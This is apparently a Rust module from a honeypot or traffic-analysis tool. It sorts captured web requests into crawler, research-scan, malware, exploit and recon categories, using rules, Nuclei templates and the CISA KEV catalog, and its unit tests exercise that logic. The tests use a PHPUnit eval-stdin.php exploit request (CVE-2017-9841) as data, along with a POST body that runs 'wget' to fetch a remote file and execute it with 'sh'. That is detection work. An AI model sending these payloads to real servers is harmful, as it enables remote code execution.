//! Classification (spec 11 §6, D-030, D-072): one category per record, the main story, from these
//! sources in order of authority:
//!
//! 1. **Identity.** An address in a crawler's published range is a crawler; one in a research
//!    scanner's range, or a request matching a `research-scan` rule (a scanner's own user agent),
//!    is a research scan. Whatever else it sent, that is who sent it.
//! 2. **The rules.** Of the rules a record matches, the most telling category wins, in the order of
//!    which categories are declared (malware before exploit before credential, and so on).
//! 3. **Nuclei.** A request for a path a Nuclei template with a CVE requests is an exploit attempt
//!    (unless a rule already said malware); a path only CVE-less templates request is recon.
//! 4. **AI agents.** A user agent ai.robots.txt names is a crawler (a claim).
//! 5. Otherwise `scan-only` without a payload, else `unknown`.
//!
//! Every rule matched, every CVE (the rules' and the templates'), and which of them CISA's KEV
//! catalog lists are kept whatever the category.

use crate::analyze::Fields;
use crate::feeds::agents::Family;
use crate::feeds::tables::{Enrichment, Tables};

use super::Pack;
use super::Rule;
use super::engine::Category;

/// What classification found for one record.
#[derive(Debug, Default)]
pub struct Verdict<'a> {
    /// The category.
    pub category: Option<Category>,
    /// The rules matched, in pack order.
    pub rules: Vec<&'a Rule>,
    /// CVEs, from the rules and the Nuclei templates.
    pub cves: Vec<String>,
    /// The CVEs CISA's KEV catalog lists.
    pub kev: Vec<String>,
    /// The Nuclei templates whose path was requested.
    pub nuclei: Vec<String>,
}

impl Verdict<'_> {
    /// The category, `unknown` if none.
    pub fn category(&self) -> Category {
        self.category.unwrap_or(Category::Unknown)
    }
}

fn push_unique(list: &mut Vec<String>, item: &str) {
    if !list.iter().any(|x| x == item) {
        list.push(item.to_owned());
    }
}

/// Classifies one record.
pub fn classify<'a>(
    pack: &'a Pack,
    tables: Option<&Tables>,
    identity: Option<&Enrichment>,
    family: Option<&Family>,
    fields: &Fields,
    payload: &[u8],
) -> Verdict<'a> {
    let mut v = Verdict {
        rules: pack.matches(fields, payload),
        ..Verdict::default()
    };
    for rule in &v.rules {
        for cve in &rule.cve {
            push_unique(&mut v.cves, cve);
        }
    }
    let by_rules = if v.rules.iter().any(|r| r.category == Category::ResearchScan) {
        Some(Category::ResearchScan)
    } else {
        v.rules.iter().map(|r| r.category).min()
    };
    let mut nuclei_category = None;
    if let (Some(t), Some(path)) = (tables, fields.path.as_deref()) {
        for entry in t.nuclei(path) {
            push_unique(&mut v.nuclei, &entry.id);
            for cve in &entry.cves {
                push_unique(&mut v.cves, cve);
            }
            let c = if entry.cves.is_empty() {
                Category::Recon
            } else {
                Category::Exploit
            };
            nuclei_category = Some(nuclei_category.map_or(c, |n: Category| n.min(c)));
        }
    }
    if let Some(t) = tables {
        v.kev = v.cves.iter().filter(|c| t.kev(c)).cloned().collect();
    }
    let identity = identity.and_then(|e| {
        if e.types.iter().any(|t| t.starts_with("crawler:")) {
            Some(Category::Crawler)
        } else if e.types.iter().any(|t| t.starts_with("scanner:")) {
            Some(Category::ResearchScan)
        } else {
            None
        }
    });
    let by_agent = matches!(family, Some(Family::Ai(..))).then_some(Category::Crawler);
    v.category = identity
        .or(by_rules.filter(|c| *c == Category::ResearchScan))
        .or(match (by_rules, nuclei_category) {
            // A template's CVE outranks a rule's lesser category, but not malware.
            (Some(r), Some(Category::Exploit)) => Some(r.min(Category::Exploit)),
            (Some(r), _) => Some(r),
            (None, n) => n,
        })
        .or(by_agent)
        .or(Some(if payload.is_empty() {
            Category::ScanOnly
        } else {
            Category::Unknown
        }));
    v
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::analyze;

    fn http(request: &str) -> (Fields, Vec<u8>) {
        let bytes = request.as_bytes().to_vec();
        (analyze::fields(false, 80, &bytes), bytes)
    }

    #[test]
    fn precedence() {
        let pack = super::super::built_in().unwrap();
        let category = |e: Option<&Enrichment>, f: Option<&Family>, req: &str| {
            let (fields, bytes) = http(req);
            classify(&pack, None, e, f, &fields, &bytes).category()
        };
        let exploit = "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1\r\n\r\n";
        assert_eq!(category(None, None, exploit), Category::Exploit);
        // A dropper outranks the exploit it rides on.
        let both = "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1\r\n\r\n<?php system('cd /tmp; wget http://198.51.100.7/x; sh x');";
        assert_eq!(category(None, None, both), Category::Malware);
        // Identity outranks the rules.
        let scanner = Enrichment {
            types: vec!["scanner:censys".into()],
            ..Enrichment::default()
        };
        assert_eq!(
            category(Some(&scanner), None, exploit),
            Category::ResearchScan
        );
        let crawler = Enrichment {
            types: vec!["crawler:googlebot".into(), "cloud:gcp".into()],
            ..Enrichment::default()
        };
        assert_eq!(category(Some(&crawler), None, exploit), Category::Crawler);
        // A scanner's own user agent is identity too.
        let censys =
            "GET /.env HTTP/1.1\r\nUser-Agent: Mozilla/5.0 (compatible; CensysInspect/1.1)\r\n\r\n";
        assert_eq!(category(None, None, censys), Category::ResearchScan);
        // An AI agent's claim counts only when nothing else does.
        let ai = Family::Ai("GPTBot".into(), "OpenAI".into());
        assert_eq!(
            category(None, Some(&ai), "GET /page HTTP/1.1\r\n\r\n"),
            Category::Crawler
        );
        assert_eq!(category(None, Some(&ai), exploit), Category::Exploit);
        assert_eq!(
            category(None, None, "GET /page HTTP/1.1\r\n\r\n"),
            Category::Unknown
        );
        let empty = classify(&pack, None, None, None, &Fields::default(), b"");
        assert_eq!(empty.category(), Category::ScanOnly);
        let v = {
            let (fields, bytes) = http(exploit);
            classify(&pack, None, None, None, &fields, &bytes)
                .cves
                .clone()
        };
        assert_eq!(v, ["CVE-2017-9841"]);
    }

    #[test]
    fn nuclei_and_kev() {
        let pack = super::super::built_in().unwrap();
        let (feeds, _) = crate::feeds::catalog::all(&driveby_config::file::FeedsConfig::default());
        let feed = |name: &str| feeds.iter().find(|f| f.name == name).unwrap();
        let mut tables = Tables::default();
        tables
            .add(
                feed("nuclei"),
                b"/x/rce.cgi\tvendor-rce\tcritical\tCVE-2024-0001\n/x/info.php\tphpinfo\tlow\t\n/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php\tCVE-2017-9841\tcritical\tCVE-2017-9841\n".to_vec(),
            )
            .unwrap();
        tables
            .add(
                feed("cisa-kev"),
                br#"{"vulnerabilities":[{"cveID":"CVE-2024-0001"},{"cveID":"CVE-2017-9841"}]}"#
                    .to_vec(),
            )
            .unwrap();
        let run = |req: &str| {
            let (fields, bytes) = http(req);
            let v = classify(&pack, Some(&tables), None, None, &fields, &bytes);
            (
                v.category(),
                v.cves.clone(),
                v.kev.clone(),
                v.nuclei.clone(),
                v.rules.len(),
            )
        };
        assert_eq!(
            run("GET /x/rce.cgi?a=1 HTTP/1.1\r\n\r\n"),
            (
                Category::Exploit,
                vec!["CVE-2024-0001".to_owned()],
                vec!["CVE-2024-0001".to_owned()],
                vec!["vendor-rce".to_owned()],
                0
            )
        );
        assert_eq!(run("GET /x/info.php HTTP/1.1\r\n\r\n").0, Category::Recon);
        // The rule and the template name the same CVE once.
        let (c, cves, kev, nuclei, rules) =
            run("GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1\r\n\r\n");
        assert_eq!(
            (c, cves.len(), kev.len(), nuclei.len(), rules),
            (Category::Exploit, 1, 1, 1, 1)
        );
        // Recon by a rule, exploit by a template's CVE: the CVE wins.
        let (fields, bytes) = http("GET /x/rce.cgi HTTP/1.1\r\nUser-Agent: sqlmap/1.7\r\n\r\n");
        let v = classify(&pack, Some(&tables), None, None, &fields, &bytes);
        assert_eq!(v.category(), Category::Exploit);
        assert_eq!(v.rules[0].category, Category::Recon);
    }
}
